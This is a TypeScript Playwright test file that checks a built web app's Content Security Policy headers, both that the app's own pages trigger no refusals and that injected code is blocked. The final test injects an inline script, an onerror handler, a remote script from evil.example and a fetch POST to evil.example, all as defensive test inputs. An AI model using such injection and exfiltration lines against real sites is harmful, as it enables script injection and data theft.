// @vitest-environment node
/**
 * The built app under its own headers (milestone 21, decision 1085): the pages a member opens ask
 * for nothing the policy refuses, and a script that got into a page does not run.
 */
import type { Page } from "playwright";
import { afterAll, beforeAll, describe, expect, it, vi } from "vitest";
import { contentPolicy, inlineScripts } from "../headers";
import { type BuiltApp, startBuiltApp } from "./built-app";

vi.setConfig({ testTimeout: 90_000 });

describe("the policy", () => {
  it("names the page's own script by its hash, and the environment's API", () => {
    const html = '<script>a()</script><script type="module" src="/x.js"></script>';
    expect(inlineScripts(html)).toEqual(["'sha256-qVpDBgj7bpq5hMAcGp3AOc79J3Y1Z4HvySTwKrWDoy4='"]);
    const policy = contentPolicy("https://api.example/", html);
    expect(policy).toContain("connect-src 'self' https://api.example;");
    expect(policy).toMatch(/script-src 'self' 'sha256-[^;' ]+';/);
    expect(policy).toContain("frame-ancestors 'none'");
  });
});

describe("the built app under its headers", () => {
  let app: BuiltApp;
  beforeAll(async () => {
    app = await startBuiltApp({ main: {} });
  }, 180_000);
  afterAll(async () => {
    await app?.close();
  });

  /** Opens a page, and gives what the policy refused on it. */
  async function open(path: string, ready: (page: Page) => Promise<unknown>) {
    app.signIn("u1");
    const context = await app.browser.newContext();
    const page = await context.newPage();
    await page.addInitScript(() => {
      const refused: string[] = [];
      Object.assign(window, { refused });
      document.addEventListener("securitypolicyviolation", (event) =>
        refused.push(`${event.effectiveDirective} ${event.blockedURI}`),
      );
    });
    const answer = await page.goto(`${app.origin}${path}`);
    await ready(page);
    await page.waitForLoadState("networkidle").catch(() => {});
    const refused = () => page.evaluate(() => (window as unknown as { refused: string[] }).refused);
    return { page, answer, refused, close: () => context.close() };
  }

  it("refuses nothing the app's own pages ask for", async () => {
    const pages: Record<string, (page: Page) => Promise<unknown>> = {
      "/": (page) => page.locator("main").waitFor(),
      // An article with code and mathematics, a page with a diagram, and players.
      "/items/a1": (page) => page.locator(".reader-code").waitFor(),
      "/items/mm2": (page) => page.locator(".reader-diagram img").waitFor(),
      "/items/mm1": (page) => page.locator("main figure").first().waitFor(),
      "/encyclopedia": (page) => page.locator("main").waitFor(),
      "/periodicals": (page) => page.locator("main").waitFor(),
      "/membership": (page) => page.locator("main").waitFor(),
    };
    for (const [path, ready] of Object.entries(pages)) {
      const { refused, answer, close } = await open(path, ready);
      expect(answer?.headers()["content-security-policy"], path).toContain("script-src 'self'");
      expect(await refused(), path).toEqual([]);
      await close();
    }
  });

  it("runs no script that got into a page, and sends nothing to another site", async () => {
    const { page, refused, close } = await open("/", (page) => page.locator("main").waitFor());
    const ran = await page.evaluate(async () => {
      const script = document.createElement("script");
      script.textContent = "window.ran = 'inline'";
      document.body.append(script);
      const image = document.createElement("div");
      image.innerHTML = `<img src="data:," onerror="window.ran = 'handler'">`;
      document.body.append(image);
      const remote = document.createElement("script");
      remote.src = "https://evil.example/a.js";
      document.body.append(remote);
      const sent = await fetch("https://evil.example/", { method: "POST", body: "words" }).then(
        () => true,
        () => false,
      );
      await new Promise((resolve) => setTimeout(resolve, 300));
      return { ran: (window as unknown as { ran?: string }).ran ?? null, sent };
    });
    expect(ran).toEqual({ ran: null, sent: false });
    expect((await refused()).join("\n")).toMatch(
      /script-src-elem[\s\S]*connect-src https:\/\/evil/,
    );
    await close();
  });
});
